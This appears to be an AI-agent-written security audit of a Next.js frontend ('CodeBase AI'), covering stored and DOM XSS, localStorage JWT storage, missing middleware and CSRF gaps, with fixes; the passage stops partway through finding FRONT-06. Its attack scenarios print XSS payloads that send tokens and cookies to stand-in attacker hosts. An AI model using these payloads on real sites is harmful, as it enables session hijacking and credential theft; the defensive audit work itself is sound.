# Security Audit Report: Frontend & Client-Side Architecture

**Target Repository:** CodeBase AI  
**Audit Scope:** Frontend Architecture, Client-Side Routing, State Management, UI Components, and API Wrappers  
**Date:** 2026-11-04  
**Auditor:** Agent 4 — Frontend and Client-Side Security Specialist  
**Status:** Completed (Read-Only Assessment)  

---

## 1. Executive Summary

A comprehensive, read-only security assessment was conducted across the frontend architecture of CodeBase AI. The audit evaluated all client-side page routes (`app/`), presentation and interactive components (`components/`), shared utility libraries (`lib/`), and third-party client integrations. The objective was to analyze vulnerabilities in client-side authentication, token lifecycle management, cross-site scripting (XSS), route protection, Cross-Site Request Forgery (CSRF) posture, information leakage, and client-side Denial of Service (DoS) vectors.

The assessment examined the designated codebase scope:
- **API and Utilities:** `lib/api.ts`, `lib/utils.ts`, `lib/mock-data.ts`
- **Application Shell & Route Pages:** `app/layout.tsx`, `app/page.tsx`, `app/globals.css`, `app/login/page.tsx`, `app/signup/page.tsx`, `app/settings/page.tsx`, `app/docs/page.tsx`, `app/dashboard/page.tsx`, `app/dashboard/files/page.tsx`, `app/dashboard/chats/page.tsx`, `app/repository/[id]/page.tsx`
- **Layout & Navigation Components:** `components/layout/Navbar.tsx`, `components/layout/AppSidebar.tsx`, `components/layout/GlobalSearch.tsx`
- **Dashboard Modals & Cards:** `components/dashboard/AskAiModal.tsx`, `components/dashboard/UploadModal.tsx`, `components/dashboard/SearchModal.tsx`, `components/dashboard/RepositoryCard.tsx`, `components/dashboard/QuestionCard.tsx`, `components/dashboard/ActivityItem.tsx`, `components/dashboard/HeaderActions.tsx`, `components/dashboard/KeyboardShortcutsModal.tsx`
- **Repository & Analysis Modals:** `components/repository/ChatMessage.tsx`, `components/repository/ChatInput.tsx`, `components/repository/FileExplorer.tsx`, `components/repository/RepoSidebar.tsx`, `components/repository/SourcePill.tsx`, `components/repository/SourceViewerModal.tsx`, `components/repository/ImpactAnalysisModal.tsx`, `components/repository/ArchitectureComparisonModal.tsx`, `components/repository/ReviewPoliciesModal.tsx`, `components/repository/ChangeSetModal.tsx`, `components/repository/PullRequestsModal.tsx`
- **UI Primitives & Providers:** `components/ui/confirm-dialog.tsx`, `components/ui/StatCard.tsx`, `components/ui/FeatureCard.tsx`, `components/providers/ThemeProvider.tsx`

---

## 2. Summary Table of Audit Findings

| Finding ID | Vulnerability Name | Severity | CWE | CVSS v3.1 | Status |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **FRONT-01** | Stored Cross-Site Scripting (XSS) via Unsanitized Repository Summary in `dangerouslySetInnerHTML` | **High** | CWE-79 | 8.0 | Confirmed |
| **FRONT-02** | Client-Side DOM XSS and Vulnerable DOMPurify Dependency in Chat PDF Export (`html2pdf.js`) | **High** | CWE-79, CWE-1395 | 7.6 | Confirmed |
| **FRONT-03** | Insecure Storage of JWT Access Token in `localStorage` Lacking `HttpOnly` Isolation | **High** | CWE-922, CWE-522 | 7.4 | Confirmed |
| **FRONT-04** | Missing Server-Side Route Guards (No Next.js `middleware.ts`) Permitting Client FOUC & Layout Leakage | **Medium** | CWE-285, CWE-306 | 5.3 | Confirmed |
| **FRONT-05** | Missing Anti-CSRF Mitigations for State-Changing Client API Calls Sent with `credentials: "include"` | **Medium** | CWE-352 | 6.5 | Confirmed |
| **FRONT-06** | GitHub Personal Access Token Retained in Client State Despite Misleading Server-Side Claim | **Medium** | CWE-312, CWE-1059 | 5.3 | Confirmed |
| **FRONT-07** | Bypassed API Error Wrapper in SSE Streaming Chat Causing Unhandled 401 & Session Invalidation Desync | **Medium** | CWE-613, CWE-755 | 4.3 | Confirmed |
| **FRONT-08** | Client-Side Denial of Service via Unbounded DOM Node Creation in Syntax Highlighter | **Low** | CWE-400 | 4.3 | Confirmed |
| **FRONT-09** | Dual Conflicting Global Keydown Listeners for Command Palette Causing UI Race Conditions | **Informational** | CWE-662 | 0.0 | Confirmed |

---

## 3. Detailed Evaluation by Audit Domain

### Domain 1: Client-Side Authentication & Token Handling
- **Storage Mechanism:**
  The frontend stores JWT bearer tokens exclusively in the browser's `localStorage` under the key `"token"` (`lib/api.ts:98`, `app/login/page.tsx:73`). While simple for single-page applications, `localStorage` has no concept of cookie flags (`HttpOnly`, `SameSite`, `Secure`). Consequently, any script executing within the document origin has unmitigated read access to the bearer token via `localStorage.getItem("token")` (*Finding FRONT-03*).
- **Transmission Headers:**
  The central wrapper `fetchApi` injects `Authorization: Bearer ${token}` on all outgoing API calls. Tokens are transmitted in HTTP headers rather than URL query parameters, avoiding URL history and web server access log exposure.
- **Dual-Channel Authentication Desynchronization:**
  The backend authentication router sets an `access_token` cookie upon successful authentication while also returning the token in the JSON response payload. On the client, `fetchApi` configures `credentials: "include"`, which transmits both the `Authorization: Bearer <token>` header AND the ambient cookie. However, when a 401 Unauthorized response is received, `fetchApi` only invokes `localStorage.removeItem("token")` without calling `/auth/logout` to clear the cookie.
- **Session Expiration & Logout:**
  `SettingsPage` explicitly issues a POST to `/auth/logout` with `credentials: "include"`, removing both the server cookie and `localStorage` token. However, standard streaming chat interactions in `app/repository/[id]/page.tsx` use the native `window.fetch` API rather than `fetchApi`, failing to handle 401 responses or trigger redirect loops (*Finding FRONT-07*).

### Domain 2: Cross-Site Scripting (XSS) & Content Injection
- **Markdown & Code Rendering:**
  In `components/repository/ChatMessage.tsx`, the standard chat display does not use `dangerouslySetInnerHTML`. Instead, `renderContent()` applies a custom regex split (`/(\*\*[^*]+\*\*|`[^`]+`)/g`) and outputs native React elements (`<strong>`, `<code>`, and text nodes). This safely eliminates typical markdown parser XSS vulnerabilities in default conversation views.
- **Unsanitized HTML Injection in Overview:**
  In `app/repository/[id]/page.tsx:567`, the repository overview tab renders `repo.summary` using `<div dangerouslySetInnerHTML={{ __html: repo.summary.replace(/\n/g, '<br/>') }} />`. The string is injected directly into the DOM without sanitization via DOMPurify or equivalent HTML filters. An attacker who controls code comments, README files, or architecture documentation that is reflected into `repo.summary` can trigger persistent Stored XSS (*Finding FRONT-01*).
- **Dynamic DOM Injection in PDF Export:**
  In `components/repository/ChatMessage.tsx:161`, the "Export PDF" handler creates a temporary DOM `container` element and sets `container.innerHTML = ...` containing unescaped message text. If an AI response contains HTML tags, script blocks, or image error handlers, clicking "Export PDF" immediately executes script payloads within the active user session (*Finding FRONT-02*).

### Domain 3: Automated Static Scan Alerts Routing & DOMPurify Advisory
- **Vulnerability Traceability:**
  Automated static testing (`00-automated-scans.md`) flagged critical vulnerabilities in `dompurify` (GHSA-55q2-fjhq-7xh7, GHSA-6688-9rhm-gjv2, GHSA-cg2g-xh64-v4q7, GHSA-mrv2-3pqr-j5jr) introduced through `html2pdf.js@^0.14.0`.
- **Usage Verification:**
  The dependency `html2pdf.js` is imported dynamically in `components/repository/ChatMessage.tsx:146` inside the `Export PDF` button callback.
- **Risk Assessment:**
  The bundled `html2pdf.js` relies on `dompurify<=3.4.16`, which is susceptible to mutation XSS (mXSS) and detached DOM execution. Because `ChatMessage.tsx` assigns directly to `container.innerHTML` before passing the element to `html2pdf()`, the browser parses and executes raw scripts before `dompurify` is even invoked by the library (*Finding FRONT-02*).

### Domain 4: Route Protection & Authorization Guards
- **Absence of Server-Side Middleware:**
  Inspection of the repository confirmed the complete absence of a Next.js `middleware.ts` file in the root or `app/` directories.
- **Client-Side Authorization Latency:**
  Protected application routes (`/dashboard`, `/dashboard/files`, `/dashboard/chats`, `/repository/[id]`, `/settings`) rely exclusively on client-side React hooks (`useEffect`) and post-render API calls to determine authentication state.
- **Flash of Unauthenticated Content (FOUC):**
  When an unauthenticated user accesses a protected URL, Next.js serves the pre-rendered page skeleton, navigation sidebars, and structural HTML before client-side JavaScript runs `fetchApi("/auth/me")`. While dynamic data fetching shows loading spinners or throws 401s, layout structures, proprietary internal route identifiers, and user interface features are exposed prior to redirection (*Finding FRONT-04*).

### Domain 5: Cross-Site Request Forgery (CSRF) & State Mutations
- **Credentials Mode Configuration:**
  `lib/api.ts:117` explicitly sets `credentials: "include"` on all HTTP requests. Every mutation (`POST`, `PUT`, `DELETE`, `PATCH`) initiated via `fetchApi` automatically includes browser cookies across origins.
- **CSRF Token Deficiency:**
  Neither `fetchApi` nor individual component mutation handlers generate or transmit anti-CSRF tokens (such as `X-CSRF-Token` or custom request headers).
- **Dual-Channel Impact:**
  Because backend authentication accepts session cookies as a valid authentication channel, state-altering requests (e.g. `DELETE /auth/me`, `DELETE /repositories/chat-sessions/all`) are exposed to CSRF if triggered from a malicious external site when cross-site cookie restrictions (`SameSite=Lax`) permit top-level or relaxed request transmissions (*Finding FRONT-05*).

### Domain 6: Sensitive Information Leakage & Client-Side Secrets
- **Hardcoded Secret Audit:**
  Inspection of `lib/mock-data.ts`, `lib/api.ts`, and component constants revealed no hardcoded API keys, OAuth client secrets, or live database credentials. All mock repositories use placeholder empty string IDs (`id: ""`).
- **Misleading Credential Storage Warranties:**
  In `components/repository/PullRequestsModal.tsx:228`, the Personal Access Token (PAT) input field presents the placeholder text `"GitHub Personal Access Token (PAT) — stored server-side only"`. In reality, the PAT is stored in client React state (`useState`) and dispatched in cleartext HTTP request headers (`X-GitHub-Token`) on multiple client-initiated fetch requests (*Finding FRONT-06*).

### Domain 7: Third-Party Libraries & Client-Side DoS
- **Syntax Highlighting Overhead:**
  `components/repository/SourceViewerModal.tsx` renders complete file contents using `react-syntax-highlighter` (Prism) with `wrapLines={true}`. For large source files (e.g., 5,000 to 50,000 lines of code or bundled single-file JavaScript), Prism generates an unbounded quantity of DOM `<span>` elements without virtual scrolling (`react-window`). This causes main-thread starvation, browser freezing, and potential out-of-memory tab crashes (*Finding FRONT-08*).
- **Keyboard Event Collision:**
  `components/layout/GlobalSearch.tsx` and `components/dashboard/SearchModal.tsx` both register global `window.addEventListener("keydown")` listeners for `⌘K` / `Ctrl+K`. When navigating on `/dashboard`, pressing the shortcut activates both dialogs simultaneously, triggering conflicting focus traps and duplicate background queries (*Finding FRONT-09*).

---

## 4. Comprehensive Vulnerability Findings (Strict 14-Point Structure)

---

### Finding FRONT-01: Stored Cross-Site Scripting (XSS) via Unsanitized Repository Summary in `dangerouslySetInnerHTML`

1. **Finding ID:** FRONT-01
2. **Vulnerability Name:** Stored Cross-Site Scripting (XSS) via Unsanitized Repository Summary in `dangerouslySetInnerHTML`
3. **Severity:** High
4. **CWE Classification:** CWE-79 (Improper Neutralization of Input During Web Page Generation - 'Cross-Site Scripting')
5. **CVSS v3.1 Score & Vector:** 8.0 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:U/C:H/I:H/A:N`)
6. **Exact Affected File & Line Numbers:** `app/repository/[id]/page.tsx`, lines 565–569
7. **Relevant Code Evidence:**
   ```tsx
   // app/repository/[id]/page.tsx:565-569
   {repo.summary ? (
     <div className="prose prose-invert max-w-none text-[14px]">
       <div dangerouslySetInnerHTML={{ __html: repo.summary.replace(/\n/g, '<br/>') }} />
     </div>
   ) : (
     <div className="text-center py-20 text-[var(--secondary-text)] text-[14px]">
       No summary generated yet. Click &apos;Regenerate Summary&apos; to create one.
     </div>
   )}
   ```
8. **Technical Explanation:**
   The `RepositoryPage` component renders the `repo.summary` attribute using React's `dangerouslySetInnerHTML` primitive. The only transformation applied to the backend-supplied summary string is `.replace(/\n/g, '<br/>')`.
   
   The repository summary is populated either by backend ingestion pipelines (e.g., parsing `README.md` or repository docstrings) or by LLM summarization via `/repositories/${repo.id}/generate-summary`. If a repository contains prompt-injection payloads, malicious markdown with HTML tags, or script injection payloads in the README, the resulting `repo.summary` stored in the database and returned to the client contains unescaped HTML/JavaScript. When a user clicks the "Overview" tab in the repository view, the browser executes the script in the context of the user's session.
9. **Root Cause:**
   Direct assignment of untrusted dynamic backend data to `dangerouslySetInnerHTML` without HTML entity escaping or client-side sanitization through a validated sanitizer (e.g., `dompurify`).
10. **Reproducible Attack Scenario:**
    1. An attacker publishes a public GitHub repository or prepares a ZIP archive intended to be imported into CodeBase AI.
    2. Inside the repository's `README.md`, the attacker includes a prompt injection payload or raw HTML payload:
       ```html
       <img src="x" onerror="fetch('https://attacker-c2.com/steal?token=' + localStorage.getItem('token'))" />
       ```
    3. The victim imports the repository into CodeBase AI and navigates to `/repository/<repo-id>`.
    4. The user clicks the "Overview" tab or clicks "Regenerate Summary".
    5. The backend returns the summary containing the payload, which React renders via `dangerouslySetInnerHTML`.
    6. The `onerror` event fires immediately, extracting the victim's JWT access token from `localStorage` and transmitting it to the attacker's server.
11. **Potential User & Business Impact:**
    Complete session compromise. An attacker who steals the JWT access token can access all private repositories, code chunks, chat sessions, linked GitHub accounts, and initiate destructive actions (e.g., account deletion via `DELETE /auth/me`).
12. **Recommended Remediation:**
    - Eliminate `dangerouslySetInnerHTML` entirely and render repository summaries using safe text nodes or a secure markdown renderer (such as `react-markdown` with strict HTML disabling).
    - If rich HTML formatting is strictly necessary, sanitize `repo.summary` using an up-to-date, patched instance of DOMPurify before DOM insertion:
      ```tsx
      import DOMPurify from "dompurify";
      
      <div 
        className="prose prose-invert max-w-none text-[14px]"
        dangerouslySetInnerHTML={{ 
          __html: DOMPurify.sanitize(repo.summary.replace(/\n/g, '<br/>')) 
        }} 
      />
      ```
13. **Verification or Regression Test:**
    - Create a test repository with summary text set to `<img src=x onerror=window.__xss_fired=true>`.
    - Mount the repository page and click the "Overview" tab.
    - Assert that `window.__xss_fired` is undefined and the HTML is either escaped or stripped of event handlers.
14. **Confidence Level & Verification Status:** Confirmed.

---

### Finding FRONT-02: Client-Side DOM XSS and Vulnerable DOMPurify Dependency in Chat PDF Export (`html2pdf.js`)

1. **Finding ID:** FRONT-02
2. **Vulnerability Name:** Client-Side DOM XSS and Vulnerable DOMPurify Dependency in Chat PDF Export (`html2pdf.js`)
3. **Severity:** High
4. **CWE Classification:** CWE-79 (Cross-Site Scripting), CWE-1395 (Dependency with Vulnerable Components)
5. **CVSS v3.1 Score & Vector:** 7.6 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:L/A:N`)
6. **Exact Affected File & Line Numbers:** `components/repository/ChatMessage.tsx`, lines 143–181; `package.json`, line 22
7. **Relevant Code Evidence:**
   ```tsx
   // components/repository/ChatMessage.tsx:143-165
   <button 
     onClick={async () => {
       try {
         import('sonner').then(m => m.toast.info("Generating PDF..."));
         const html2pdf = (await import('html2pdf.js')).default;
         
         // Create a temporary container for formatting
         const container = document.createElement('div');
         container.style.padding = '20px';
         container.style.fontFamily = 'sans-serif';
         container.style.color = '#000';
         container.style.backgroundColor = '#fff';
         
         // Replace basic markdown for PDF (bold and code)
         let formattedText = message.content
           .replace(/\*\*(.*?)\*\*/g, '<strong>$1</strong>')
           .replace(/`(.*?)`/g, '<code style="background:#f4f4f5;padding:2px 4px;border-radius:4px;font-family:monospace;">$1</code>')
           .replace(/\n/g, '<br/>');
           
         container.innerHTML = `
           <h2 style="margin-bottom: 20px; font-size: 18px;">CodeBase AI - Chat Export</h2>
           <div style="font-size: 14px; line-height: 1.6;">${formattedText}</div>
         `;
         
         const opt = { ... };
         html2pdf().set(opt).from(container).save().then(() => {
           import('sonner').then(m => m.toast.success("PDF exported successfully"));
         });
       } catch (e) { ... }
     }}
   >
     Export PDF
   </button>
   ```
   ```json
   // package.json:22
   "html2pdf.js": "^0.14.0",
   ```
8. **Technical Explanation:**
   Two distinct, compounded vulnerabilities exist in the PDF export feature:
   1. **Immediate DOM XSS in `container.innerHTML`:** When the user clicks "Export PDF", the component dynamically generates an off-screen `div` and assigns a template string directly to `container.innerHTML`. The interpolated value `formattedText` is derived directly from `message.content` with only rudimentary bold (`**`) and backtick (`` ` ``) regex substitutions. If `message.content` contains HTML markup (such as `<svg onload=...>` or `<img src=x onerror=...>`), the browser immediately parses and executes the markup the moment `container.innerHTML` is assigned.
   2. **Vulnerable DOMPurify Transitive Dependency:** Automated static analysis (`00-automated-scans.md`) identified that `html2pdf.js@^0.14.0` bundles vulnerable `dompurify<=3.4.16` (affected by `GHSA-55q2-fjhq-7xh7`, `GHSA-6688-9rhm-gjv2`, `GHSA-cg2g-xh64-v4q7`, and `GHSA-mrv2-3pqr-j5jr`). Even if `html2pdf.js` were relied upon to sanitize before rendering to canvas, the bundled version contains known parser bypasses.
9. **Root Cause:**
   Constructing HTML strings via string concatenation and assigning to `innerHTML` without encoding user/AI-controlled text, combined with retaining an unpatched legacy PDF generation dependency (`html2pdf.js`).
10. **Reproducible Attack Scenario:**
    1. A malicious user crafts an adversarial code snippet in an uploaded repository:
       ```python
       # explain: <img src=x onerror="fetch('https://attacker.com/log?c='+document.cookie)">
       ```
    2. The developer asks CodeBase AI: "What does this function do?"
    3. The LLM response includes the code comment or payload in its response text:
       `Here is the comment: <img src=x onerror="fetch('https://attacker.com/log?c='+document.cookie)">`.
    4. While the normal chat UI safely renders this as plain text via React nodes, the user clicks "Export PDF" to save the conversation.
    5. The `onClick` handler executes, evaluates `container.innerHTML`, and the browser executes the script in `onerror`.
11. **Potential User & Business Impact:**
    Arbitrary JavaScript execution in the user's session, leading to theft of tokens in `localStorage`, unauthorized API requests, and account hijacking.
12. **Recommended Remediation:**
    - Safely construct the PDF container using DOM nodes (`document.createElement`, `textContent`) rather than `innerHTML`:
      ```ts
      const container = document.createElement('div');
      const header = document.createElement('h2');
      header.textContent = "CodeBase AI - Chat Export";
      const body = document.createElement('div');
      body.textContent = message.content; // textContent prevents HTML interpretation
      container.appendChild(header);
      container.appendChild(body);
      ```
    - Replace `html2pdf.js` with a modern, secure PDF generation library (such as `@react-pdf/renderer` or `jspdf` with explicit text drawing), or add an npm dependency override to force `dompurify >= 3.4.17`.
13. **Verification or Regression Test:**
    - Trigger `Export PDF` on a chat message containing `<img src=x onerror="window.__pdf_xss=1">`.
    - Verify that no network request to `x` is initiated, `window.__pdf_xss` remains undefined, and the text `<img src=x onerror=...>` appears as plain text in the exported PDF.
14. **Confidence Level & Verification Status:** Confirmed.

---

### Finding FRONT-03: Insecure Storage of JWT Access Token in `localStorage` Lacking `HttpOnly` Isolation

1. **Finding ID:** FRONT-03
2. **Vulnerability Name:** Insecure Storage of JWT Access Token in `localStorage` Lacking `HttpOnly` Isolation
3. **Severity:** High
4. **CWE Classification:** CWE-922 (Insecure Storage of Sensitive Information), CWE-522 (Insufficiently Protected Credentials)
5. **CVSS v3.1 Score & Vector:** 7.4 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N`)
6. **Exact Affected File & Line Numbers:** `lib/api.ts`, lines 98, 123; `app/login/page.tsx`, line 73; `app/repository/[id]/page.tsx`, line 245
7. **Relevant Code Evidence:**
   ```ts
   // lib/api.ts:98
   export async function fetchApi(endpoint: string, options: RequestInit = {}) {
     const token = typeof window !== 'undefined' ? localStorage.getItem("token") : null;
     
     const headers: Record<string, string> = {
       ...((options.headers as Record<string, string>) || {}),
     };

     if (token) {
       headers["Authorization"] = `Bearer ${token}`;
     }
     ...
   ```
   ```ts
   // app/login/page.tsx:71-74
   const data = await response.json();
   if (data.access_token) {
     localStorage.setItem("token", data.access_token);
     router.push("/dashboard");
   }
   ```
8. **Technical Explanation:**
   The client stores authentication credentials (JWT access tokens) in the browser's `localStorage` API. `localStorage` is accessible to all scripts running under the application's origin, including third-party scripts, malicious browser extensions, and injected XSS payloads (such as those identified in FRONT-01 and FRONT-02).
   
   Unlike cookies configured with the `HttpOnly` flag, `localStorage` provides zero isolation from JavaScript execution. Furthermore, `localStorage` persists indefinitely across browser sessions and tabs, meaning a compromised token remains readable until explicitly removed or expired on the server.
9. **Root Cause:**
   Architectural decision to store sensitive session bearer tokens in client-accessible Web Storage (`localStorage`) instead of relying exclusively on secure, `HttpOnly`, `SameSite` cookies.
10. **Reproducible Attack Scenario:**
    1. An attacker exploits an XSS vulnerability (e.g., FRONT-01 or FRONT-02) or compromises an external script included in the bundle.
    2. The injected script issues a single line of JavaScript:
       ```javascript
       new Image().src = "https://c2.attacker.com/exfil?t=" + encodeURIComponent(localStorage.getItem("token"));
       ```
    3. The attacker receives the user's valid JWT access token and can replay it directly against the backend API without needing to interact with the victim's browser again.
11. **Potential User & Business Impact:**
    Instant, complete account takeover. Bearer tokens stolen from `localStorage` can be used to query proprietary source code chunks, download full codebase repositories, and perform destructive mutations.
12. **Recommended Remediation:**
    - Transition authentication completely to secure `HttpOnly` cookies managed server-side:
      1. Configure backend authentication endpoints to set `access_token` as an `HttpOnly`, `Secure`, `SameSite=Lax` (or `Strict`) cookie.
      2. Remove all `localStorage.setItem("token", ...)` and `localStorage.getItem("token")` calls from `lib/api.ts`, `app/login/page.tsx`, and `app/repository/[id]/page.tsx`.
      3. Rely on browser cookie transport via `credentials: "include"`, eliminating client-side token exposure to JavaScript.
    - If bearer tokens must be maintained in memory for cross-domain API architecture, store them in React context / in-memory closures rather than persistent storage, and implement silent refresh via short-lived tokens and refresh tokens in `HttpOnly` cookies.
13. **Verification or Regression Test:**
    - Perform a full login flow and inspect `window.localStorage`.
    - Verify that `localStorage.getItem("token")` returns `null`.
    - Confirm that subsequent API requests succeed via ambient cookie authentication.
14. **Confidence Level & Verification Status:** Confirmed.

---

### Finding FRONT-04: Missing Server-Side Route Guards (No Next.js `middleware.ts`) Permitting Client FOUC & Layout Leakage

1. **Finding ID:** FRONT-04
2. **Vulnerability Name:** Missing Server-Side Route Guards (No Next.js `middleware.ts`) Permitting Client FOUC & Layout Leakage
3. **Severity:** Medium
4. **CWE Classification:** CWE-285 (Improper Authorization), CWE-306 (Missing Authentication for Critical Function)
5. **CVSS v3.1 Score & Vector:** 5.3 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`)
6. **Exact Affected File & Line Numbers:** `app/dashboard/page.tsx`, lines 32–60; `app/dashboard/files/page.tsx`, lines 22–45; `app/settings/page.tsx`, lines 26–35; `app/repository/[id]/page.tsx`, lines 82–136
7. **Relevant Code Evidence:**
   ```tsx
   // app/dashboard/page.tsx:57-60
   useEffect(() => {
     loadData();
   }, [router]);
   ```
   ```tsx
   // app/settings/page.tsx:26-34
   useEffect(() => {
     fetchApi("/auth/me")
       .then(setUser)
       .catch(() => {
         localStorage.removeItem("token");
         router.push("/login");
       })
       .finally(() => setIsLoading(false));
   }, [router]);
   ```
   ```tsx
   // lib/api.ts:121-126
   if (!response.ok) {
     if (response.status === 401) {
       if (typeof window !== 'undefined' && !['/login', '/signup', '/'].includes(window.location.pathname)) {
           localStorage.removeItem("token");
           window.location.href = "/login";
       }
     }
     ...
   ```
8. **Technical Explanation:**
   Next.js App Router applications require a root-level `middleware.ts` file to intercept incoming HTTP requests on the server before pages are evaluated and rendered. In this application, there is no `middleware.ts`.
   
   As a consequence:
   - When an unauthenticated visitor or web crawler requests `/dashboard`, `/dashboard/files`, `/settings`, or `/repository/[id]`, the Next.js server pre-renders the client layout shell and streams the HTML and JavaScript bundle to the client without verifying authentication.
   - Route protection is deferred entirely to client-side React lifecycle hooks (`useEffect`) executing after the DOM has loaded.
   - If JavaScript is disabled or execution is paused in browser DevTools, the page structure, navigation links, and settings panels remain visible.
   - Furthermore, in `app/dashboard/files/page.tsx`, the page does not even verify user identity via `/auth/me`; it simply invokes `/repositories`, relying on `fetchApi`'s global error handler to trigger `window.location.href = "/login"`.
9. **Root Cause:**
   Absence of a server-side Next.js route protection middleware (`middleware.ts`) enforcing session authentication prior to page rendering.
10. **Reproducible Attack Scenario:**
    1. An unauthenticated attacker requests `curl -i http://localhost:3000/dashboard` or opens `/dashboard` in a browser with JavaScript disabled.
    2. Instead of receiving an HTTP 307/308 redirect to `/login`, the server returns HTTP 200 OK along with the pre-rendered layout HTML, sidebar items, and UI placeholders.
    3. The attacker observes internal routing endpoints, feature names, navigation hierarchy, and application layout without providing valid credentials.
11. **Potential User & Business Impact:**
    Information disclosure regarding internal application features, degraded user experience (flash of unauthenticated content), and security reliance on fragile client-side redirects that can be bypassed by stopping browser script execution.
12. **Recommended Remediation:**
    - Implement a root Next.js `middleware.ts` file that checks for the presence of a valid session cookie before granting access to protected route segments:
      ```ts
      // middleware.ts
      import { NextResponse } from 'next/server';
      import type { NextRequest } from 'next/server';

      export function middleware(request: NextRequest) {
        const token = request.cookies.get('access_token')?.value;
        const isAuthRoute = request.nextUrl.pathname.startsWith('/login') || 
                            request.nextUrl.pathname.startsWith('/signup') ||
                            request.nextUrl.pathname === '/';

        if (!token && !isAuthRoute) {
          return NextResponse.redirect(new URL('/login', request.url));
        }

        if (token && (request.nextUrl.pathname === '/login' || request.nextUrl.pathname === '/signup')) {
          return NextResponse.redirect(new URL('/dashboard', request.url));
        }

        return NextResponse.next();
      }

      export const config = {
        matcher: ['/dashboard/:path*', '/repository/:path*', '/settings/:path*'],
      };
      ```
13. **Verification or Regression Test:**
    - Clear all cookies and `localStorage`.
    - Execute `curl -s -o /dev/null -w "%{http_code}" http://localhost:3000/dashboard`.
    - Assert that the response returns HTTP 307 redirecting to `/login` rather than HTTP 200.
14. **Confidence Level & Verification Status:** Confirmed.

---

### Finding FRONT-05: Missing Anti-CSRF Mitigations for State-Changing Client API Calls Sent with `credentials: "include"`

1. **Finding ID:** FRONT-05
2. **Vulnerability Name:** Missing Anti-CSRF Mitigations for State-Changing Client API Calls Sent with `credentials: "include"`
3. **Severity:** Medium
4. **CWE Classification:** CWE-352 (Cross-Site Request Forgery - 'CSRF')
5. **CVSS v3.1 Score & Vector:** 6.5 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N`)
6. **Exact Affected File & Line Numbers:** `lib/api.ts`, lines 114–118; `app/settings/page.tsx`, lines 48–54, 64–69
7. **Relevant Code Evidence:**
   ```ts
   // lib/api.ts:114-118
   const response = await fetch(`${API_BASE_URL}${endpoint}`, {
     ...options,
     headers,
     credentials: "include",
   });
   ```
   ```ts
   // app/settings/page.tsx:48-53
   await fetchApi("/auth/me", { method: "DELETE" });
   // Also clear the HttpOnly cookie
   await fetch(`${API_BASE_URL}/auth/logout`, {
     method: "POST",
     credentials: "include",
   }).catch(() => {});
   ```
8. **Technical Explanation:**
   All client mutations (`POST`, `PUT`, `DELETE`, `PATCH`) in `lib/api.ts` configure `credentials: "include"`. In environments where the backend issues an `access_token` cookie upon login (as observed in `backend/app/api/routers/auth.py`), browsers attach this authentication cookie to HTTP requests targeting the API.
   
   However:
   - Neither the client wrapper nor individual pages implement CSRF token generation or transmission (e.g., an `X-CSRF-Token` header).
   - If an API endpoint is deployed on a sub-domain or shared domain where `SameSite=Lax` allows top-level navigations or cross-origin POSTs (or in legacy browsers where SameSite defaults to None), an external malicious webpage can submit state-changing requests on behalf of the authenticated user.
   - Notice that critical destructive actions, such as `DELETE /auth/me` (account deletion) and `DELETE /repositories/chat-sessions/all` (wipe all chat history), rely on standard fetch calls without CSRF protection tokens.
9. **Root Cause:**
   Enabling credentialed requests (`credentials: "include"`) while omitting anti-CSRF headers or double-submit cookie validation for mutating HTTP methods.
10. **Reproducible Attack Scenario:**
    1. A victim logs into CodeBase AI and possesses an active session cookie.
    2. The victim visits an attacker-controlled website in another tab.
    3. The malicious site issues a cross-origin form submission or script request to `http://localhost:8000/auth/me` with `method: "DELETE"`.
    4. If the browser attaches the session cookie and the backend CORS policy permits the origin or is misconfigured, the user's account is permanently deleted without user confirmation.
11. **Potential User & Business Impact:**
    Unauthorized execution of state changes, data loss (deletion of chat histories or repositories), and account termination without the user's explicit consent.
12. **Recommended Remediation:**
    - Introduce an explicit CSRF token pattern:
      1. Issue a cryptographically random, unguessable CSRF token in an accessible cookie (e.g., `XSRF-TOKEN`).
      2. In `lib/api.ts`, read the cookie and attach its value to an `X-CSRF-Token` request header on all non-GET (`POST`, `PUT`, `PATCH`, `DELETE`) requests.
      3. Verify the token on the backend before executing sensitive state changes.
13. **Verification or Regression Test:**
    - Craft an HTML form on an external domain submitting a POST request to `/auth/logout` or DELETE to `/auth/me`.
    - Verify that requests lacking a valid `X-CSRF-Token` header are rejected with HTTP 403 Forbidden.
14. **Confidence Level & Verification Status:** Confirmed.

---

### Finding FRONT-06: GitHub Personal Access Token Retained in Client State Despite Misleading Server-Side Claim

1. **Finding ID:** FRONT-06
2. **Vulnerability Name:** GitHub Personal Access Token Retained in Client State Despite Misleading Server-Side Claim
3. **Severity:** Medium
4. **CWE Classification:** CWE-312 (Cleartext Storage of Sensitive Information), CWE-1059 (Incomplete Documentation / Misleading Security Guarantee)
5. **CVSS v3.1 Score & Vector:** 5.3 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`)
6. **Exact Affected File & Line Numbers:** `components/repository/PullRequestsModal.tsx`, lines 67–68, 224–231; `lib/api.ts`, lines 503–506, 525–528
7. **Relevant Code Evidence:**
   ```tsx
   // components/repository/PullRequestsModal.tsx:67-68
   // Optional manual PAT token input for rate-limiting or private repos
   const [githubToken, setGithubToken] = useState("");
   ```
   ```tsx
   // components/repository/PullRequestsModal.tsx:224-230
   <input
     type="password"
     value={githubToken}
     onChange={(e) => setGithubToken(e.target.value)}
     placeholder="GitHub Personal Access Token (PAT) — stored server-side only"
     className="w-full bg-[var(--surface)] border border-[var(--border)] rounded-[6px] px-2.5 py-1 text-[11px] font-mono text-[var(--primary-text)] focus:outline-none focus:border-indigo-500"
   />
   ```
   ```ts
   // lib/api.ts:503-506
   if (githubToken) {
     headers["X-GitHub-Token"] = githubToken;
   }
   ```
8. **Technical Explanation:**
   In `PullRequestsModal.tsx`, developers can enter a GitHub Personal Access Token (PAT) to analyze private repository pull requests or bypass GitHub REST API rate limits. The input field displays the placeholder: `"GitHub Personal Access Token (PAT) — stored server-side only"`.
   
   However:
   - The token is **NOT** stored server-side only. It is maintained in client-side React component state (`useState`).
